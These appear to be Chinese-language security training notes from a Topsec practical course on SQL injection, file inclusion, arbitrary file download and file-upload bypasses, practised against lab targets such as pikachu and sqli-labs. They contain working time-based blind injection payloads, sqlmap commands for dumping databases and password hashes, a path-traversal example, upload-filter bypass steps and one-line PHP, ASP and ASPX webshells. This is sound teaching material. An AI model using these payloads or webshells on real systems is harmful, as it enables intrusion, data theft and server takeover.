# sql注入,文件包含,上传,下载

天融信实训

# sql下

## 基于时间的盲注

```
if(length(database())<5,sleep(10),0))   #假如数据长度小于5，则休眠10秒，否则不休眠
```

此处出现一个错误：若使用or链接，则会出现500错误，务必使用and

```
name=kobe' and if(length(database())<10, sleep(3), 0)--+
```

  

也可在bp中爆破

```
if(ascii(substr(database(),1,1))=112,sleep(10),0)
```

  

第一张表：

(select table_name from information_schema.tables where table_schema=database() limit 0,1)

爆破第一张表的长度：

kobe+%27+and+sleep(if(length((select table_name from information_schema.tables where table_schema=database() limit 0,1))=8,3,0))+%23

爆破第一张表

kobe+%27+and+sleep(if(substr((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)='h',3,0))+%23

## 宽字节

  

## sqlmap

所有的数据库

Sqlmap –u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) --dbs

当前数据库

Sqlmap –u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) --current-db

查询当前数据库的所有表

Sqlmap –u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) –D 数据库名 --tables

查询某个表的字段

Sqlmap –u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) –D 数据库名 –T 表名 --columns

查询某个表的所有数据

Sqlmap –u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) –D 数据库名 –T 表名 –C 字段名 --dump

查询当前mysql的当前用户

Sqlmap –u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) --current-user（--users）所有用户

查询当前mysql的密码hash

sqlmap –u [http://xxx/sqli-labs/Less-1/?id=1](http://xxx/sqli-labs/Less-1/?id=1) --passwords

查询当前mysql的用户权限

sqlmap -u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) --privileges

查询当前用户的是否是管理员

sqlmap -u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) --is=dba

查询当前主机名

sqlmap -u [http://www.xxx.com/login.php?id=1](http://www.xxx.com/login.php?id=1) --hostname

# 文件包含

Web 开发中经常使用“包含”函数引入公共代码（如页头、页脚、配置文件）。  
如果包含的**文件路径**能够被用户控制，且程序未做充分过滤，攻击者就可以恶意操纵这个路径，让服务器**包含意料之外的文件**，从而造成信息泄露或代码执行。

**PHP 中典型的包含函数：**

- `include()`：找不到只会警告，脚本继续执行
- `require()`：找不到被包含的文件会产生致命错误，停止脚本执行
- `include_once()`
- `require_once()`

```
<?php
  $file = $_GET['page'];
include($file);
?>
```

大多数情况下，文件包含函数中包含的代码文件是固定的，因此也不会出现安全问题。 但是，有些时候，文件包含的代码文件被写成了一个**变量**，且这个变量可以**由前端用户传进来**，这种情况下，如果没有做足够的安全考虑，则可能会引发文件包含漏洞。 攻击者会指定一个“意想不到”的文件让包含函数去执行，从而造成恶意操作。

  

```
<?php @eval($_POST['123']);?>
```

可写入图片

随后返回上传图片的相对路径

包含不存在的文件导致报错:`http://127.0.0.1/pikachu/vul/fileinclude/fi_local.php?filename=file7.php&submit=%E6%8F%90%E4%BA%A4%E6%9F%A5%E8%AF%A2`

从报错信息可看出文件包含函数用的是include(), 被包含的文件路径为`pikachu\vul\fileinclude\include\file7.php`

# 文件下载

当我们点击下载链接时便会向后台发送一个请求, 该请求一般会包含需要下载的文件名, 后台收到请求后便会执行下载代码, 若后台没有对文件名进行安全判断的话, 则可能引发文件下载漏洞

例如, 攻击者提交的并不是常规的文件名称, 而是一个精心构造的路径(如`../../etc/passwd`), 那么就会导致敏感文件被下载

f12 查看下载文件的地址来可知, 其所处文件目录是`/pikachu/vul/unsafedownload/download/`

# 文件上传

当用户点击上传文件按钮时，后台会对上传的文件进行安全判断，例如是否是指定的类型、后缀名或大小等等, 然后将其按照设计的格式进行重命名后存储在指定的目录

若后台对上传的文件没有进行任何的安全判断或者判断条件不够严谨, 则很可能会被黑客上传恶意文件导致网站被getshell

![](../assets/1784202307018-fde1be9c-7934-4c14-84f-db932fa4.png)

  

## 前端验证

### 方法1:抓包修改文件后缀

首先新建一个txt文本文件并写入webshell代码, 将其后缀名修改成jpg

使用burpsuite拦截上传shell.jpg的数据包, 随后将后缀名jpg修改成php后再放包, 文件上传成功后返回文件的相对路径`uploads/shell.php`

### 方法2: 浏览器禁用javascript

## MIME验证

抓包修改`content_type`值就能绕过验证

## getimagesize()验证

### 绕过思路

`getimagesize()`函数会通过读取文件头部的几个字符串(即文件头), 来判断是否为正常图片的头部

可通过制作图片木马或再木马文件内容头部添加`GIF89a`(Gif图片文件头), 然后利用文件包含漏洞来解析图片木马

  

  

## 一般文件上传检测方式

客户端JavaScript检测（检测文件扩展名）

服务端MIME类型检测（检测content-type内容）

服务端目录路径检测（检测跟path参数相关的内容）

服务端文件扩展名检测 (检测跟文件extension相关的内容)

服务端文件内容检测（检测内容是否合法是否含有恶意代码）

  

## Webshell

WebShell就是以ASP、PHP、JSP或者CGI等网页文件形式存在的一种命令执行环境，也可以将其称之为

一种网页后门。攻击者在入侵了一个网站后，通常会将这些asp或php后门文件与网站服务器web目录下

正常的网页文件混在一起，然后使用浏览器来访问这些后门，得到一个命令执行环境，以达到控制网站

服务器的目的（可以上传下载或者修改文件，操作数据库，执行任意命令等）。

### 常用一句话shell

php一句话木马： <?php @eval($_POST[value]);?>

eval函数：把字符串作为php代码执行

asp一句话木马： <%eval request("value")%>

aspx一句话木马：

<%@ Page Language="Jscript"%><%eval(Request.Item["value"])%>

制作一句话图片马： copy 1.jpg/b+1.php/a 2.jpg
